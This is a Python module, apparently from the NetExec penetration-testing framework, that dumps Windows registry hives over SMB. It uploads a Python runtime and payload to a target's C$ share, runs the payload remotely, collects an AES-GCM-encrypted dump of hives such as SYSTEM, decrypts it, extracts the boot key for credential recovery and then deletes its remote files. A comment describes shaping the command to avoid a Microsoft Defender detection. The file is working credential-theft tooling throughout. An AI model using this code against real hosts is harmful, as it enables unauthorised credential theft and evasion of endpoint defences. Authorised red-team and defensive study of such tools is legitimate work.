import os
import struct
import tempfile
import time
from io import BytesIO
from pathlib import Path

from cryptography.exceptions import InvalidTag
from cryptography.hazmat.primitives.ciphers.aead import AESGCM
from impacket.examples.secretsdump import LocalOperations
from impacket.smbconnection import SessionError
from nls_runtime_nxc import RUNTIME_DIR

from nxc.helpers.misc import gen_random_string
from nxc.paths import DATA_PATH, TMP_PATH

# Kept in sync with nxc/data/nls/nls_payload.py
DUMP_MAGIC = b"NLSDMP01"
DUMP_FILE_HEADER = struct.Struct("<8sIII")   # magic, version, count, reserved
DUMP_BLOB_HEADER = struct.Struct("<16sII12s16s")  # name, original_size, cipher_size, nonce, tag
BLOB_AAD = struct.Struct("<16sI")   # name, original_size

PAYLOAD_FILE = "nls_payload.py"


class NLSDump:
    def __init__(self, connection):
        self.connection = connection
        self.logger = connection.logger
        self.share = "C$"
        self.tmp_share = "\\Windows\\Temp\\"
        self.tmp_dir = "C:\\Windows\\Temp\\"
        self.folder_name = gen_random_string(8)
        self.remote_share_dir = f"{self.tmp_share}{self.folder_name}"
        self.remote_exec_dir = f"{self.tmp_dir}{self.folder_name}"
        self.uploaded = []
        self.local_hive_paths = []
        self.hives = None

    def upload_file(self, local_path, remote_path):
        with open(local_path, "rb") as handle:
            self.connection.conn.putFile(self.share, remote_path, handle.read)
        self.uploaded.append(remote_path)

    def setup(self):
        self.logger.display(f"Uploading Python embeddable runtime to {self.share}{self.remote_share_dir}")
        self.connection.conn.createDirectory(self.share, self.remote_share_dir)
        for local_path in (*RUNTIME_DIR.iterdir(), Path(DATA_PATH, "nls", PAYLOAD_FILE)):
            self.upload_file(local_path, f"{self.remote_share_dir}\\{local_path.name}")

    def execute(self):
        # get_output=False avoids the UNC redirection pattern that Defender flags as SuspRemoteCmdCommand
        exec_payload = f"{self.remote_exec_dir}\\{PAYLOAD_FILE}"
        exec_dump = f"{self.remote_exec_dir}\\dump.enc"
        command = f"{self.remote_exec_dir}\\python.exe {exec_payload} {exec_dump}"
        self.logger.display("Executing NLS payload on target")
        self.connection.execute(command, get_output=False)

        share_key = f"{self.remote_share_dir}\\dump.enc.key"
        key_hex = None
        for attempt in range(30):
            time.sleep(2)
            key_buffer = BytesIO()
            try:
                self.connection.conn.getFile(self.share, share_key, key_buffer.write)
                candidate = key_buffer.getvalue().decode("ascii").strip()
            except (OSError, SessionError):
                self.logger.debug(f"Waiting for payload to finish (attempt {attempt + 1}/30)")
                continue
            if candidate and len(candidate) == 64:
                key_hex = candidate
                break
            self.logger.debug(f"Key file present but incomplete, payload still writing (attempt {attempt + 1}/30)")
        if not key_hex:
            self.logger.fail("NLS payload did not produce a key file after 60s (AV may have blocked execution)")
            return None, None

        share_dump = f"{self.remote_share_dir}\\dump.enc"
        dump_buffer = BytesIO()
        self.connection.conn.getFile(self.share, share_dump, dump_buffer.write)
        return dump_buffer.getvalue(), key_hex

    def decrypt(self, dump_data, key_hex):
        """Decrypt an NLSDMP01 dump into {name: hive_bytes}."""
        key = bytes.fromhex(key_hex)
        aesgcm = AESGCM(key)

        magic, version, count, _ = DUMP_FILE_HEADER.unpack_from(dump_data, 0)
        if magic != DUMP_MAGIC:
            raise ValueError(f"Bad dump magic: {magic!r}")
        if version != 1:
            raise ValueError(f"Unsupported NLS dump version: {version}")

        hives = {}
        offset = DUMP_FILE_HEADER.size
        for _ in range(count):
            name_bytes, original_size, cipher_size, nonce, tag = DUMP_BLOB_HEADER.unpack_from(dump_data, offset)
            offset += DUMP_BLOB_HEADER.size
            ciphertext = dump_data[offset:offset + cipher_size]
            offset += cipher_size
            name = name_bytes.rstrip(b"\x00").decode("ascii")
            aad = BLOB_AAD.pack(name_bytes, original_size)
            hives[name] = aesgcm.decrypt(nonce, ciphertext + tag, aad)
            self.logger.debug(f"Decrypted {name} hive ({original_size} bytes)")
        self.logger.debug(f"Dump contains {count} hives: {', '.join(hives.keys())}")
        return hives

    def get_hives(self):
        """Upload, execute, decrypt and cache hives. Returns dict or empty dict on failure."""
        if self.hives is not None:
            return self.hives
        try:
            self.setup()
            dump_data, aes_key = self.execute()
            if dump_data is None:
                self.hives = {}
                return self.hives
            self.hives = self.decrypt(dump_data, aes_key)
            self.logger.success("Retrieved encrypted hive dump from target")
            return self.hives
        except (OSError, SessionError, ValueError, struct.error, InvalidTag) as e:
            self.logger.fail(f"NLS dump failed: {e}")
            self.hives = {}
            return self.hives
        finally:
            self.cleanup_remote()

    def write_hive(self, name, data):
        os.makedirs(TMP_PATH, exist_ok=True)
        fd, path = tempfile.mkstemp(prefix=f"nxc_nls_{name}_", suffix=".hive", dir=TMP_PATH)
        self.local_hive_paths.append(path)   # track before write so a failing write still gets cleaned
        with os.fdopen(fd, "wb") as handle:
            handle.write(data)
        return path

    def get_bootkey(self, hives):
        """Write the SYSTEM hive to disk and extract the boot key."""
        system_path = self.write_hive("SYSTEM", hives["SYSTEM"])
        return LocalOperations(system_path).getBootKey()

    def cleanup_remote(self):
        for remote_path in self.uploaded:
            try:
                self.connection.conn.deleteFile(self.share, remote_path)
            except (OSError, SessionError) as e:
                self.logger.fail(f"Could not delete {remote_path}: {e}")
        # dump.enc / dump.enc.key are not created if the payload was blocked before writing them, so a missing file here is expected, not a failure
        for remote_path in (f"{self.remote_share_dir}\\dump.enc", f"{self.remote_share_dir}\\dump.enc.key"):
            try:
                self.connection.conn.deleteFile(self.share, remote_path)
            except (OSError, SessionError) as e:
                self.logger.debug(f"Could not delete {remote_path}: {e}")
        try:
            self.connection.conn.deleteDirectory(self.share, self.remote_share_dir)
        except (OSError, SessionError) as e:
            self.logger.fail(f"Could not delete directory {self.remote_share_dir}: {e}")

    def cleanup_local(self):
        for path in self.local_hive_paths:
            try:
                Path(path).unlink(missing_ok=True)
            except OSError as e:
                self.logger.fail(f"Could not delete local hive {path}: {e}")
        self.local_hive_paths = []
